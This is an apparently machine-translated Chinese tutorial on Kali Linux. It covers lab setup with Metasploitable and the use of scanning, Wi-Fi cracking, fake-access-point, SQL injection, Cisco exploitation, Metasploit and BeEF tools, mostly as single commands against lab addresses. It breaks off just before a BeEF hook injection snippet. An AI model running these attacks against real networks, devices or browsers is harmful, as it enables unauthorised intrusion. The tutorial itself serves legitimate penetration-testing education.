# Kali Linux - 快速指南

## Kali Linux - 安装和配置

Kali Linux 是道德黑客最好的安全包之一，包含一组按类别划分的工具。它是一个开源的，其官方网页是 [https://www.kali.org。](https://www.kali.org/)

一般来说，Kali Linux 可以作为操作系统安装在机器上，作为虚拟机，我们将在下一节中讨论。安装 Kali Linux 是一个实用的选择，因为它提供了更多工作和组合工具的选项。您还可以创建实时启动 CD 或 USB。所有这些都可以在以下链接中找到：[https://www.kali.org/downloads/](https://www.kali.org/downloads/)

**BackTrack**是 Kali Linux 发行版的旧版本。最新版本是 Kali 2016.1，并且更新非常频繁。

![Linux发行版](img/b52ccd1e788cd309d93208f4f11d7195.png)

安装 Kali Linux -
*   首先，我们将下载 Virtual box 并安装它。
*   稍后，我们将下载并安装 Kali Linux 发行版。

### 下载并安装 Virtual Box

当您想在 Kali Linux 上测试您不确定的东西时，`Virtual Box` 特别有用。当您想尝试未知的软件包或测试代码时，在 `Virtual Box` 上运行 Kali Linux 是安全的。

在 `Virtual Box` 的帮助下，您可以在系统上安装 Kali Linux（不是直接安装在硬盘中）以及主要操作系统（可以是 MAC、Windows 或其他版本的 Linux）。

让我们了解如何在系统上下载并安装 `Virtual Box`。

**步骤 1** - 要下载，请访问 [https://www.virtualbox.org/wiki/Downloads](https://www.virtualbox.org/wiki/Downloads)。根据您的操作系统，选择正确的软件包。在这种情况下，它将是 Windows 的第一个，如以下屏幕截图所示。

![虚拟盒首页](img/4709da0d0f28fdfa8578d1ea5c7e8d42.png)

**步骤 2** - 单击“下一步”。

![设置](img/25c9042a4c96d345de5507946705989c.png)

**步骤 3** - 下一页将为您提供选择要安装应用程序的位置的选项。在这种情况下，让我们将其保留为默认值，然后单击“下一步”。

![自定义设置](img/84dfe5741d6ae1f3b6eff9cb06f4d002.png)

**步骤 4** - 单击“下一步”，将弹出以下自定义设置屏幕截图。选择您想要安装的功能，然后单击“下一步”。

![定制功能](img/a4ca42dbd0eca1bb9e8574eed57bb5d9.png)

**步骤 5** - 单击“是”继续安装。

![网络接口](img/34d77e69d032c4d7616b296588441b9f.png)

**步骤 6** - 弹出“准备安装”屏幕。单击安装。

![准备安装](img/8c613790cac9f41e50057c80cdb98b02.png)

**步骤 7** - 单击“完成”按钮。

![完成安装](img/014bc44eb444ecbb875d4a098b59d144.png)

`Virtual Box` 应用程序现在将打开，如以下屏幕截图所示。现在我们已准备好安装本手册的其余主机，这也建议用于专业用途。

![虚拟管理器](img/e802e4901ed9897b535ae5ee1848774a.png)

### 安装 Kali Linux

现在我们已经成功安装了 `Virtual Box`，让我们继续下一步并安装 Kali Linux。

**步骤 1** - 从其官方网站下载 Kali Linux 软件包：[https://www.kali.org/downloads/](https://www.kali.org/downloads/)

![进攻性安全](img/3e741b8d6b4d6db91ed0d8597fac29f7.png)

**步骤 2** - 单击 `VirtualBox → 新建`，如以下屏幕截图所示。

![机器新](img/b9893a6dc90beba8f541bf650d25ded4.png)

**步骤 3** - 选择正确的虚拟硬盘文件，然后单击“打开”。

![硬盘文件](img/df434b55a12df8ed3889c465c9b8695c.png)

**步骤 4** - 弹出以下屏幕截图。单击“创建”按钮。

![创造](img/54172e878736dfe5a3e06f20eadb4ccf.png)

**步骤 5** - 启动 Kali 操作系统。默认用户名是 `root`，密码是 `toor`。

![卡利操作系统](img/6c1feff06a3172b60b7014ad69688231.png)

### 更新卡利

不断将 Kali Linux 及其工具更新到新版本以保持功能非常重要。以下是更新 Kali 的步骤。

**步骤 1** - 转到应用程序 → 终端。然后，输入 `apt-get update`，更新将会发生，如下图所示。

![应用](img/7bc1549ce5e6a3fecab0972c3e3b2436.png)

![终端](img/c19b997b0ad8ce51dc180cdd7578bf7f.png)

**步骤 2** - 现在要升级工具，请输入 `apt-get update`，然后将下载新软件包。

![升级](img/c952cc24311cd86e569a533b6cd18e50.png)

**步骤 3** - 它将询问您是否要继续。输入 `Y` 和 `Enter`。

![输入 Y](img/1de57614e9fb88a4788cc549f9e859cf.png)

**步骤 4** - 要升级到较新版本的操作系统，请键入 `apt-get distupgrade`。

![远程升级](img/1103b3aedbac5e00ed956b5c519f8010.png)

### 实验室设置

本节我们将搭建另一台测试机，借助Kali Linux的工具进行测试。

**步骤 1** - 下载 `Metasploitable`，这是一台 Linux 机器。可以从 `Rapid7` 官方网页下载：[https://information.rapid7.com/metasploitabledownload.html ?LS=1631875&CS=web](https://information.rapid7.com/metasploitable-download.html?LS=1631875&CS=web)

![元分析](img/6984d159da78fcdbe6a056d86074f106.png)

**第 2 步** - 提供您的详细信息进行注册。填写完上面的表格后，我们就可以下载软件了。

![注册](img/29adedf35ff41640473943a064eb51d0.png)

**步骤 3** - 单击 `VirtualBox → 新建`。

![机器新](img/b9893a6dc90beba8f541bf650d25ded4.png)

**步骤 4** - 单击“使用现有虚拟硬盘文件”。浏览您下载 `Metasploitable` 的文件并单击 `Open`。

![现有硬盘](img/218222d1abf69ead0d6d734437b1290c.png)

**步骤 5** - 弹出创建虚拟机的屏幕。单击“创建”。

![机器弹出窗口](img/4b0adf4a1bbbbf199b38b0a336b7d19c.png)

默认用户名是 `msfadmin`，密码是 `msfadmin`。

![登录详细信息](img/b0b6d91d4708a8371f22637378bed27c.png)

## Kali Linux - 信息收集工具

本章我们将讨论Kali Linux的信息收集工具。

### NMAP 和 ZenMAP

`NMAP` 和 `ZenMAP` 是 Kali Linux 中道德黑客扫描阶段的有用工具。`NMAP` 和 `ZenMAP` 实际上是相同的工具，但是 `NMAP` 使用命令行，而 `ZenMAP` 有 GUI。

`NMAP` 是一个用于网络发现和安全审核的免费实用工具。许多系统和网络管理员还发现它对于网络清单、管理服务升级计划以及监控主机或服务正常运行时间等任务很有用。

`NMAP` 以新颖的方式使用原始 IP 数据包来确定网络上哪些主机可用、这些主机提供哪些服务（应用程序名称和版本）、它们正在运行哪些操作系统（和操作系统版本）、数据包过滤器/防火墙的类型正在使用等。

现在，让我们一步步学习如何使用`NMAP`和`ZenMAP`。

**步骤 1** - 要打开，请转到应用程序 → 01-信息收集 → `nmap` 或 `zenmap`。

![Nmap ZenMap](img/5e7058107dd02a5079f519c6f8045c41.png)

**步骤 2** - 下一步是检测目标主机的操作系统类型/版本。根据`NMAP`指示的帮助，操作系统类型/版本检测的参数是 `-O`。欲了解更多信息，请使用此链接：[https ://nmap.org/book/man-os-detection.html](https://nmap.org/book/man-os-detection.html)

我们将使用的命令是 -
```
nmap -O 192.168.1.101
```
以下屏幕截图显示了您需要在何处键入上述命令才能查看 Nmap 输出 -
![Nmap 输出](img/846376683027b7b7bff3f5d57ca9cffc.png)

**步骤 3** - 接下来，打开 TCP 和 UDP 端口。要基于 `NMAP` 扫描所有 TCP 端口，请使用以下命令 -
```
nmap -p 1-65535 -T4  192.168.1.101
```
其中参数 `-p` 表示所有需要扫描的TCP端口。在这种情况下，我们正在扫描所有端口，`-T4` 是 `NMAP` 运行时的扫描速度。

以下是结果。绿色是所有 TCP 开放端口，红色是所有关闭端口。但是，由于列表太长，`NMAP` 并未显示。

![关闭的端口](img/b4650ddad346c90137ced392ee023ed5.png)

### 隐形扫描

隐形扫描或 SYN 也称为半开放扫描，因为它不完成 TCP 三向握手。黑客向目标发送`SYN`数据包；如果收到回 `SYN/ACK` 帧，则假定目标将完成连接并且端口正在侦听。如果从目标收到 `RST`，则假定该端口不活动或已关闭。

![半开扫描](img/5fd3c09ce9a7fc45bb6c543f16e2668e.png)

![同步包](img/44aab80864dfb35eaa737c36e0ab905f.png)

现在要实际查看 `SYN` 扫描，请使用 `NMAP` 中的参数 `-sS`。以下是完整命令 -
```
nmap -sS -T4 192.168.1.101
```
以下屏幕截图显示了如何使用此命令 -
![ZenMap 命令](img/ffd7914f3eac5254d55ef130a79f9864.png)

### 搜索漏洞

`Searchsploit`是一个帮助Kali Linux用户直接从Exploit数据库存档中使用命令行进行搜索的工具。

要打开它，请转到“应用程序”→“08-漏洞利用工具”→“searchsploit”，如下图所示。

![搜索漏洞](img/f422ceec5b29ea1ad3476e7df9748dcc.png)

打开终端后，输入 `searchsploit利用索引名称`。

![利用索引名称](img/a4ac77eba77cac81b12da5c889e4d84f.png)

### 域名解析工具

在本节中，我们将学习如何使用 Kali 集成的一些 DNS 工具。基本上，这些工具有助于区域传输或域 IP 解决问题。

#### dnsenum.pl

第一个工具是 `dnsenum.pl`，它是一个 PERL 脚本，有助于将 `MX`、`A` 和其他记录连接到域。

单击左侧面板上的终端。

![终端左面板](img/538ecbd54fc6681051724d824b782851.png)

输入 `dnsenum域名`，将显示所有记录。在本例中，它显示 `A` 记录。

![域名](img/c82290674d39a298c45fd97826953d7b.png)

#### DNS映射

第二个工具是 `DNSMAP`，它有助于查找我们正在搜索的电话号码、联系人以及连接到该域的其他子域。下面是一个例子。

点击上图所示的终端，然后输入 `dnsmap域名`

![DNS 映射](img/f87ed4fdd918b132fc2faf4398a2e959.png)

#### 域名追踪器

第三个工具是 `dnstracer`，它确定给定域名服务器 (`DNS`) 从哪里获取给定主机名的信息。

单击上半部分的终端，然后输入 `dnstracer 域名`。

![域名追踪器](img/6bf0835b1273546ec34632da6292cfee.png)

### 小黑裙工具

`LBD`（负载平衡检测器）工具非常有趣，因为它们检测给定域是否使用 `DNS` 和/或 `HTTP` 负载平衡。这很重要，因为如果您有两台服务器，其中一台可能不会更新，您可以尝试利用它。以下是使用它的步骤 -

首先，单击左侧面板上的终端。

![终端左面板](img/538ecbd54fc6681051724d824b782851.png)

然后，输入 `lbd 域名`。如果它产生的结果为“FOUND”，则意味着服务器具有负载平衡。在这种情况下，结果是“NOT FOUND”。

![LBD域名](img/d69cbf65a38e486422bc24b02c1d0fed.png)

### 和平3

`Hping3` 被道德黑客广泛使用。它与 `ping` 工具几乎相似，但更先进，因为它可以绕过防火墙过滤器并使用 `TCP`、`UDP`、`ICMP` 和 `RAW-IP` 协议。它具有跟踪路由模式以及在覆盖通道之间发送文件的能力。

单击左侧面板上的终端。

![终端左面板](img/538ecbd54fc6681051724d824b782851.png)

输入 `hping3 –h`，这将显示如何使用此命令。

![和平3](img/e7b19fab24c86c7eb1af61434be6af35.png)

另一个命令是 `hping3 域或 IP 参数`

![IP参数](img/26bdc041b17ab6c0bf2ca921f17d1618.png)

## Kali Linux - 漏洞分析工具

在本章中，我们将学习如何使用一些工具来帮助我们利用设备或应用程序来获取访问权限。

### 思科工具

Kali 有一些可用于攻击 Cisco 路由器的工具。`Cisco-torch`就是这样的工具之一，用于大规模扫描、指纹识别和利用。

让我们通过单击左侧窗格来打开终端控制台。

![终端左面板](img/538ecbd54fc6681051724d824b782851.png)

然后，输入 `cisco-torch –parameter IP of host`，如果没有发现任何可利用的内容，则会显示以下结果。

![思科火炬](img/3b43e7c0f8df2c352dd543db33027c38.png)

要查看可以使用哪些参数，请输入 `cisco-torch ?`

![思科参数](img/401e165d3c48a94bdceb0ef68c872535.png)

### 思科审计工具

它是一个 PERL 脚本，可扫描 Cisco 路由器的常见漏洞。要使用它，请再次打开左窗格中的终端（如上一节所示）并输入 `CAT –h 主机名或 IP`。

您可以添加端口参数 `-p`，如下图所示，在本例中为 23 来暴力破解。

![端口参数](img/3d4ac8e6eaa0b55a094651f2ba8d8532.png)

### 思科全球剥削者

`Cisco Global Exploiter (CGE)` 是一种先进、简单且快速的安全测试工具。使用这些工具，您可以执行多种类型的攻击，如以下屏幕截图所示。但是，在实时环境中进行测试时要小心，因为其中一些可能会使思科设备崩溃。例如，选项 ![选项](img/aeebdc5920dd0450cc51622f3b915531.png) 可以停止服务。

![思科设备](img/b87a8ff0146bf4391369aeea26c10392.png)

要使用此工具，请输入 `cge.pl漏洞的 IP 地址 编号`

以下屏幕截图显示了在 Cisco 路由器上针对上面列表中的第 3 号漏洞执行的测试结果。结果表明该漏洞已被成功利用。

![思科路由器](img/8934ef1717028bda831a57dea3e252b8.png)

### 床

`BED` 是一个程序，旨在检查守护进程是否存在潜在的缓冲区溢出、格式字符串等。

![检查守护进程](img/9e713d7aaa12ea5512d3ae2558e1a1bf.png)

本例中，我们将使用 `IP 192.168.1.102` 和协议 `HTTP` 来测试测试机。

命令将为 `bed –s HTTP –t 192.168.1.102`，测试将继续。

![测试](img/f659fcc2ed540016bc90cb094270d788.png)

## Kali Linux - 无线攻击

在本章中，我们将学习如何使用Kali Linux自带的Wi-Fi破解工具。但是，重要的是您拥有的无线卡支持监控模式。

# Kali Linux - 网站渗透测试

## 蕨类 Wifi 破解器

Fern Wifi破解器是Kali拥有的破解无线的工具之一。

在打开Fern之前，我们应该将无线网卡设置为监听模式。为此，请在终端中输入`airmon-ng start wlan-0`。

![吴艾蒙](img/234b88402d066d7b83d19639e8e0c64c.png)

现在，打开 Fern 无线破解器。

**步骤1** - 应用程序→单击“无线攻击”→“Fern Wireless Cracker”。

![Fern 无线破解器](img/81eee8a3361be76cee006f6319c4fd18.png)

**步骤 2** - 选择无线卡，如以下屏幕截图所示。

![无线网卡](img/29d0113d4bec6f9b7242d91b0939ca34.png)

**步骤 3** - 单击“扫描接入点”。

![切入点](img/122fdd04fad6161cb927506867bbcb57.png)

**步骤 4** - 完成扫描后，它将显示找到的所有无线网络。在这种情况下，仅找到“WPA 网络”。

![WPA网络](img/119d68fe0b4b65020fc042086dbcb9d5.png)

**步骤 5** - 单击 WPA 网络，如上面的屏幕截图所示。它显示了找到的所有无线网络。一般来说，在 WPA 网络中，它会执行字典攻击。

**步骤 6** - 单击“浏览”并找到用于攻击的单词列表。

![单词表](img/be6ab44289a85092678744606d8e70d1.png)

**步骤 7** - 单击“Wifi 攻击”。

![无线网络攻击](img/0137c2167dbcae425015c7ca4ab887ff.png)

**步骤8** - 完成字典攻击后，它找到了密码，它将显示如下屏幕截图所示。

![字典攻击](img/edeba9d2a735d60453eb78d30d5e1642.png)

## 天运

Kismet是一款WIFI网络分析工具。它是一个 802.11 第 2 层无线网络检测器、嗅探器和入侵检测系统。它可以与任何支持原始监控 (rfmon) 模式的无线卡配合使用，并且可以嗅探 802.11a/b/g/n 流量。它通过收集数据包和隐藏网络来识别网络。

要使用它，请将无线卡设置为监视模式，然后在终端中输入`airmon-ng start wlan-0`。

![启动无线网络](img/d90913f7a1df671bb523d8c5a909c604.png)

让我们学习如何使用这个工具。

**步骤 1** - 要启动它，请打开终端并输入`kismet`。

![发射](img/69d98b3d6f1b27e85fadbafd3131ba33.png)

**步骤 2** - 单击“确定”。

![天运](img/b9b0af7010acca25c6ef5206c2f5965d.png)

**步骤 3** - 当要求启动 Kismet 服务器时单击“是”。否则它将停止运行。

![启动服务器](img/b1d003f0cb3f10ac7f3e2e596bed5462.png)

**步骤 4** - 启动选项，保留默认值。单击“开始”。

![保留默认值](img/866ad05f768ce1894dc65b78f065eff5.png)

**步骤 5** - 现在它将显示一个表格，要求您定义无线卡。在这种情况下，请单击“是”。

![定义表](img/82f10a3377cf66fa79c3e2a45b54d19e.png)

**步骤 6** - 在这种情况下，无线源是`wlan0`。必须将其写入`Intf`部分→单击“添加”。

![无线信号源](img/de5079409fe24b058126231ed36ab45e.png)

**步骤 7** - 它将开始嗅探 wifi 网络，如下面的屏幕截图所示。

![网络](img/1a3144ba0436ae2fd6474d5ce41b4751.png)

**步骤 8** - 单击任何网络，它会生成无线详细信息，如以下屏幕截图所示。

![无线网络](img/c2adf856560d1e744272f5c321d80d14.png)

## 地理信息系统

GISKismet 是一种无线可视化工具，用于以实用的方式表示使用 Kismet 收集的数据。GISKismet 将信息存储在数据库中，以便我们可以使用 SQL 查询数据并生成图表。GISKismet 目前使用 SQLite 作为数据库，使用 GoogleEarth / KML 文件进行绘图。

让我们学习如何使用这个工具。

**步骤 1** - 要打开 GISKismet，请转到：应用程序 → 单击“无线攻击”→ `giskismet`。

![Guice基斯梅特](img/8484b33e7e265f896b9b119e4ea01b75.png)

正如您在上一节中所记得的那样，我们使用 Kismet 工具来探索有关无线网络的数据以及 netXML 文件中的所有这些数据 Kismet 包。

**步骤 2** - 要将此文件导入 Giskismet，请输入`giskismet -x Kismetfilename.netxml`，它将开始导入文件。

![导入文件](img/6b394fb84ef5b26439077bac1043878d.png)

导入后，我们可以将它们导入到 Google Earth 中，即我们之前找到的热点。

**步骤 3** - 假设我们已经安装了 Google 地球，我们单击文件 → 打开 Giskismet 创建的文件 → 单击“打开”。

![谷歌地球](img/225fc86f722904c4ad1d3c0a0886149d.png)

将显示以下地图。

![地图](img/e0b328bd16076f7978baf55a24831c94.png)

## 幽灵网络钓鱼者

Ghost Phisher 是一种流行的工具，可帮助创建虚假无线接入点，然后创建中间人攻击。

**步骤 1** - 要打开它，请单击应用程序→无线攻击→“幽灵网络钓鱼”。

![幽灵网络钓鱼者](img/2935b00931d924d3b0398555d4d1dda8.png)

**步骤 2** - 打开后，我们将使用以下详细信息设置假 AP。

*   无线接口输入：`wlan0`
*   SSID：无线AP名称
*   IP 地址：AP 将拥有的 IP
*   WAP：将使用此 SSID 连接的密码

![打开幽灵网络钓鱼者](img/7b6cd0969f113edf4aba62daae2a3a63.png)

**步骤 3** - 单击`开始`按钮。

## 威菲特

它是另一种无线破解工具，可连续攻击多个WEP、WPA和WPS加密网络。

首先，无线网卡必须处于监听模式。

**步骤 1** - 要打开它，请转到应用程序 → 无线攻击 → `Wifite`。

![威菲特](img/4e1879232a298dd663fc6f8333ad4ec3.png)

**步骤 2** - 键入`wifite –showb`以扫描网络。

![无线显示](img/b5201f03fe49041c1160bb4d6758ad5c.png)

![扫描网络](img/682782b7a97a5d269f4a48a275bb4da6.png)

**步骤 3** - 要开始攻击无线网络，请单击 Ctrl + C。

![进攻](img/153928060bea4437c1c762521ac6c6f6.png)

**步骤 4** - 输入`1`破解第一个无线网络。

![先破解](img/cb60a8ff54b359855e866692116dffeb.png)

**步骤5** - 攻击完成后，将找到密钥。

![找到钥匙](img/f894d82269216bec278da93b8d7d5d18.png)

## 织女星用法

Vega 是一个免费的开源扫描仪和测试平台，用于测试 Web 应用程序的安全性。Vega 可以帮助您查找并验证 SQL 注入、跨站脚本 (XSS)、无意中泄露的敏感信息以及其他漏洞。它是用 Java 编写的，基于 GUI，可在 Linux、OS X 和 Windows 上运行。

Vega 包括一个用于快速测试的自动扫描仪和一个用于战术检查的拦截代理。Vega 可以使用网络语言 JavaScript 中强大的 API 进行扩展。官方网页是[https://subgraph.com/vega/](https://subgraph.com/vega/)

![子图](img/ba1a2f31141418150413cc603a421db7.png)

**步骤 1** - 要打开 Vega，请转到应用程序 → 03-Web 应用程序分析 → Vega

![织女星](img/c30ee157fdfe6ec6a6b82aa0128d7b3a.png)

**步骤 2** - 如果您在路径中没有看到应用程序，请键入以下命令。

![子图](img/ba1a2f31141418150413cc603a421db7.png)

**步骤 3** - 要开始扫描，请单击“+”号。

![织女星子图](img/d070bf98696254d33a6ba1ad4969c8c3.png)

**步骤 4** - 输入要扫描的网页 URL。在这种情况下，它是metasploitable机器→单击“下一步”。

![输入页面网址](img/99c89afd1e9ab0fd52d86423a5ef72ff.png)

**步骤 5** - 选中您想要控制的模块的所有框。然后，单击“下一步”。

![模块盒](img/3c31c1f82880bfe415b2696605b6c6de.png)

**步骤 6** - 在以下屏幕截图中再次单击“下一步”。

![再次下一个](img/ccdc5a354305de5cbc741c4e2b436772.png)

**步骤 7** - 单击“完成”。

![完成按钮](img/1381bc59df1a37444a641b44c2c10b51.png)

**步骤 8** - 如果弹出下表，请单击“是”。

![跟随重定向](img/6b75a0793b0d4e622ebad255e6f63ecb.png)

扫描将继续，如以下屏幕截图所示。

![扫描仪进度](img/dd072acc40bb66633576a6bd0e54bec7.png)

**步骤 9** - 扫描完成后，在左下面板上，您可以看到所有结果，根据严重程度进行分类。如果单击它，您将在右侧面板上看到漏洞的所有详细信息，例如“请求”、“讨论”、“影响”和“修复”。

![左下面板](img/71175f5f3e4e86e0899592c1a270f02d.png)

## ZapProxy

ZAP-OWASP Zed Attack Proxy 是一款易于使用的集成渗透测试工具，用于查找 Web 应用程序中的漏洞。它是一个Java 接口。

**步骤 1** - 要打开 ZapProxy，请转到应用程序 → 03-Web 应用程序分析 → `owaspzap`。

![ZapProxy](img/3a0ff6163d61b98aa175a7c7f1b942f5.png)

**步骤 2** - 单击“接受”。

![授权版本](img/89c2d24e44792fc485d65d990045479e.png)

ZAP 将开始加载。

![OWASP Zap](img/28a908c03f779266198a43a939a72090.png)

**步骤 3** - 选择以下屏幕截图所示的选项之一，然后单击“开始”。

![选择选项](img/290b2ad12f1ef05728382167b802e2e9.png)

以下网络可使用 IP 进行 Metasploit：`192.168.1.101`

![Web Metasploitable](img/a9728450a0942ce63d8df06023dcdfae.png)

**步骤 4** - 在“要攻击的 URL”处输入测试 Web 的 URL → 单击“攻击”。

![网址攻击](img/540445d88b6ef126cd2b4f3395daaf55.png)

扫描完成后，在左上角面板中您将看到所有已爬网的网站。

在左侧面板“警报”中，您将看到所有发现结果以及说明。

![警报](img/35a213cb6512aedaed75580aacd171d1.png)

**步骤 5** - 单击`Spider`，您将看到扫描的所有链接。

![蜘蛛](img/c216a016033b0b30aa67dde1a04dc65b.png)

## 数据库工具的使用

### sqlmap

sqlmap 是一个开源渗透测试工具，可以自动执行检测和利用 SQL 注入缺陷以及接管数据库服务器的过程。它配备了强大的检测引擎、最终渗透测试仪的许多利基功能以及广泛的开关，从数据库指纹识别、从数据库获取数据，到访问底层文件系统并通过输出在操作系统上执行命令。带外连接。

让我们学习如何使用sqlmap。

**步骤 1** - 要打开 sqlmap，请转到应用程序 → 04-数据库评估 → `sqlmap`。

![SQLMap](img/5c8958c8fba3d0dfe43f21d29f9a50b9.png)

具有易受 SQL 注入攻击的参数的网页是可 Metasploitable 的。

![SQL注入](img/556e38c828f98dce7e1f296f8466b539.png)

**步骤 2** - 要开始 sql 注入测试，请输入`sqlmap -u 受害者的 URL`

![网址受害者](img/1ec730bd0be195213540a63c20599e53.png)

**步骤 3** - 从结果中，您会发现某些变量容易受到攻击。

![不同的结果](img/13be9255870986ade3b51e123b272e46.png)

### sql忍者

sqlninja 是 Microsoft SQL Server 上的 SQL 注入，可实现完整的 GUI 访问。sqlninja 是一个旨在利用 Microsoft SQL Server 作为后端的 Web 应用程序上的 SQL 注入漏洞的工具。[有关此工具的完整信息可以在http://sqlninja.sourceforge.net/](http://sqlninja.sourceforge.net/)上找到

**步骤 1** - 要打开 sqlninja，请转到应用程序 → 04-数据库评估 → `sqlninja`。

![数据库评估](img/ac973979351b03d2872699521086eefc.png)

## CMS 扫描工具

### WP扫描

WPScan 是一款黑盒 WordPress 漏洞扫描程序，可用于扫描远程 WordPress 安装以查找安全问题。

**步骤 1** - 要打开 WPscan，请转到应用程序 → 03-Web 应用程序分析 → `wpscan`。

![Web应用程序](img/fbd057c76529a5b9ae2913dd411ca0b2.png)

弹出以下屏幕截图。

![扫描仪](img/1e71a1359efaf23c5915fd1de2a52e29.png)

**步骤 2** - 要扫描网站是否存在漏洞，请输入`wpscan –u 网页 URL`。

如果扫描仪未更新，它会要求您更新。我会建议这样做。

![扫描仪更新](img/fc53ca10fb6c0abf279f5ca59b8acc25.png)

扫描开始后，您将看到结果。在下面的屏幕截图中，漏洞用红色箭头表示。

![红色箭头](img/b3c2ea41b93607e07bfac0069cb76220.png)

![扫描开始](img/aa30ef49a5bb42c4e78b06598181edfe.png)

### 乔姆扫描

由于其灵活性，Joomla 可能是使用最广泛的 CMS。对于此 CMS，它是 Joomla 扫描仪。它将帮助 Web 开发人员和 Web 管理员识别其部署的 Joomla 网站上可能存在的安全漏洞。

**步骤 1** - 要打开它，只需单击终端的左侧面板，然后单击`joomscan – 参数`。

**步骤 2** - 要获取使用类型`joomscan /?`的帮助

![乔姆扫描](img/c0aca2f095991dae448ee6e9e9ffb206.png)

**步骤 3** - 要开始扫描，请输入`joomscan –u 受害者的 URL`。

![OWASP](img/33072ad967b169f136846cb5340ab94d.png)

结果将如下图所示显示。

![漏洞](img/eeebb0b0ec25ac9bdc2f4c2703dfb432.png)

![建议](img/51fe30c3575ad319af93a92874b97c3f.png)

## SSL 扫描工具

**TLSSSLed**是一个 Linux shell 脚本，用于评估目标 SSL/TLS (HTTPS) Web 服务器实现的安全性。它基于 sslscan，这是一个基于 openssl 库和`openssl s_client`命令行工具的彻底 SSL/TLS 扫描器。

当前的测试包括检查目标是否支持 SSLv2 协议、NULL 密码、基于密钥长度（40 或 56 位）的弱密码、强密码（如 AES）的可用性、数字证书是否经过 MD5 签名，以及当前的 SSL/TLS 重新协商功能。

要开始测试，请打开终端并输入`tlssled URL port`。它将开始测试证书以查找数据。

![蒂斯莱德](img/5b1f9d4786b168c9fec97d2b524447aa.png)

从结果中可以看出，该证书的有效期至 2018 年，如下图绿色所示。

![证书](img/f842a4db196d1abce46a4c77088dc1cd.png)

## w3af

`w3af` 是一个 Web 应用程序攻击和审核框架，旨在识别和利用所有 Web 应用程序漏洞。该包为框架提供了图形用户界面（GUI）。如果您只需要命令行应用程序，请安装 `w3af-console`。

该框架被称为“Web 的 Metasploit”，但实际上它的含义远不止于此，因为它还使用黑盒扫描技术发现 Web 应用程序漏洞。`w3af` 核心及其插件完全用 Python 编写。该项目拥有 130 多个插件，可识别和利用 SQL 注入、跨站脚本 (XSS)、远程文件包含等。

`步骤 1` - 要打开它，请转到应用程序 → 03-Web 应用程序分析 → 单击 `w3af`。

![应用W3af](img/55672594e4d278ccfb7365ef35200048.png)

`步骤 2` - 在“目标”上输入受害者的 URL，在本例中将是可 `metasploitable` 的网址。

![目标](img/ecd2586e909b670e580f563b4997f14e.png)

`步骤 3` - 选择配置文件 → 单击“开始”。

![个人资料开始](img/af619e6aa9b3c202b1932624f376d72e.png)

`步骤 4` - 转到“结果”，您可以看到结果的详细信息。

![寻找结果](img/a1a1687d3b8970d2663ceba987eaa984.png)

# Kali Linux - 漏洞利用工具

在本章中，我们将了解 Kali Linux 提供的各种利用工具。

## 元分析软件

正如我们之前提到的，`Metasploit` 是 `Rapid7` 的产品，大部分资源可以在他们的网页 [www.metasploit.com](https://www.metasploit.com./) 上找到。它有两个版本 - 商业版和免费版。这两个版本之间的差异不大，因此在这种情况下我们将使用社区版本（免费）。

作为一名道德黑客，您将使用嵌入了 `Metasploit` 社区版本的“Kali Ditribution”，以及其他道德黑客工具，这些工具通过节省安装时间而非常舒适。但是，如果您想作为单独的工具安装，它是一个可以安装在 Linux、Windows 和 OS X 等操作系统中的应用程序。

首先，在 Kali 中打开 `Metasploit` 控制台。然后，转到应用程序 → 漏洞利用工具 → `Metasploit`。

![漏洞利用工具](img/e07fd9e925448c44b67a6403080d334f.png)

启动后，您将看到以下屏幕，其中 `Metasploit` 的版本以红色下划线显示。

![Metasploit版本](img/c2733cd80795d830113c50802be2bf95.png)

在控制台中，如果您使用 `help` 或 `?` 符号，它将显示一个包含 `MSP` 命令及其描述的列表。您可以根据您的需求和用途进行选择。

![控制台符号](img/696599cffb2391a58fdb6003efc9cc8b.png)

另一个重要的管理命令是 `msfupdate`，它有助于使用最新的漏洞利用来更新 `Metasploit`。在控制台中运行此命令后，您将需要等待几分钟才能完成更新。

![无国界医生组织更新](img/3a7d07feef11c42ec83dcf06fdb048da.png)

它有一个很好的命令，称为 `search`，您可以使用它来查找您想要的内容，如下面的屏幕截图所示。例如，我想查找与 `Microsoft` 相关的漏洞，命令可以是 `msf >search name:Microsoft type:exploit`。

其中 `search` 是命令，`name` 是我们要查找的对象的名称，`type` 是我们要查找的脚本类型。

![搜索命令](img/a88674e220a53af82108b464151827bb.png)

另一个命令是 `info`。它提供了有关使用该模块或平台的信息、作者是谁、漏洞参考以及可能具有的有效负载限制。

![信息命令](img/2b867d9d4966398090a64f801619ef3e.png)

## 阿米蒂奇

`Armitage` GUI for `Metasploit` 是 `Metasploit` 的补充工具。它可视化目标、推荐漏洞利用并公开高级的漏洞利用后功能。

让我们打开它，但首先应该打开并启动 `metasploit` 控制台。要打开 `Armitage`，请转至应用程序 → 漏洞利用工具 → `Armitage`。

![阿米蒂奇](img/76ce86467285ba752f4a74df45f3164e.png)

单击 `“连接”` 按钮，如下图所示。

![连接](img/f0d059caf2b2a950bffa4b6eb0bbd77a.png)

当它打开时，您将看到以下屏幕。

![方便使用的](img/d084571d2c694ccb651ced3eb767f3a1.png)

`Armitage` 是用户友好的。“目标”区域列出了您已发现和正在使用的所有机器，被黑的目标是红色的，上面有雷雨。

破解目标后，您可以右键单击它并继续探索您需要执行的操作，例如探索（浏览）文件夹。

![探索](img/e6147cf17cc4113d0abdbb4a2c24d894.png)

在下面的 GUI 中，您将看到文件夹的视图，称为控制台。只需单击文件夹，您就可以在文件夹中导航，而无需使用 `Metasploit` 命令。

GUI 的右侧是列出漏洞模块的部分。

![控制台文件夹](img/8545ba56c78c589574b6e0cc2ae8a7be.png)

## 牛肉

`BeEF` 代表 `浏览器利用框架`。它是一个专注于网络浏览器的渗透测试工具。`BeEF` 允许专业渗透测试人员使用客户端攻击向量评估目标环境的实际安全状况。

首先，您必须使用以下命令更新 Kali 软件包 -

```
root@kali:/# apt-get update  
root@kali:/# apt-get install beef-xss 
```

首先，使用以下命令 -

```
root@kali:/# cd /usr/share/beef-xss  
root@kali:/# ./beef 
```

![卡利套餐](img/4703f9d5c480b1b8766d108da084ac44.png)

打开浏览器并输入用户名和密码：`beef`。

![打开浏览器](img/609ddf22027aaf59265d5976cecae70a.png)

`BeEF` 挂钩是托管在 `BeEF` 服务器上的 JavaScript 文件，需要在客户端浏览器上运行。当它发生时，它会回调 `BeEF` 服务器，传达有关目标的大量信息。它还允许针对目标运行其他命令和模块。`在此示例中， BeEF` hook的位置位于 `http://192.168.1.101:3000/hook.js`。

为了攻击浏览器，请在客户端将查看的页面中包含 JavaScript 挂钩。有多种方法可以做到这一点，但最简单的是将以下内容插入页面并以某种方式让客户端打开它。

```
